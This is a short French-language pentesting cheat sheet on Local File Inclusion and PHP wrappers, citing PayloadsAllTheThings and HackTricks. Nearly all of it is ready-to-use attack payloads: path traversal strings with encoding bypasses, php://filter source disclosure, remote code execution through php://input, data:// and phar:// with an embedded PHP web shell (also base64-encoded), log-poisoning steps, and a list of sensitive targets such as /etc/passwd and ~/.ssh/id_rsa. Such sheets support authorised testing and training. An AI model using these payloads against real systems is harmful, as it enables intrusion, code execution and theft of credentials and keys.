# LFI & PHP Wrappers

> Références complètes : [PayloadsAllTheThings - File Inclusion](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion) · [HackTricks - LFI](https://book.hacktricks.xyz/pentesting-web/file-inclusion)

## 1. Path Traversal de base & Bypasses
```text
../../../../etc/passwd
....//....//....//....//etc/passwd
..%2f..%2f..%2f..%2fetc/passwd
..%252f..%252f..%252f..%252fetc/passwd
/etc/passwd%00
```

## 2. PHP Wrappers (les indispensables)
```text
# Lire le code source PHP encodé en Base64 (évite l'exécution)
php://filter/convert.base64-encode/resource=index.php
php://filter/read=convert.base64-encode/resource=/var/www/html/config.php

# RCE via php://input (POST body: <?php system($_GET['cmd']); ?>)
php://input

# RCE via data:// (si allow_url_include=On)
data://text/plain,<?php system($_GET['cmd']); ?>
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+

# Exécution dans un ZIP uploadé
zip://uploads/archive.zip%23shell.php
phar://uploads/avatar.jpg/shell.php
```

## 3. LFI to RCE sans upload (Log Poisoning & /proc)
```text
# Injecter <?php system($_GET['cmd']); ?> dans User-Agent puis inclure :
/var/log/apache2/access.log
/var/log/nginx/access.log
/var/log/auth.log
/proc/self/environ
/proc/self/fd/0
```

## 4. Fichiers intéressants à lire
```text
/etc/passwd
/etc/hosts
/proc/self/cmdline
/proc/self/environ
/var/www/html/index.php
/app/app.py
~/.ssh/id_rsa
```
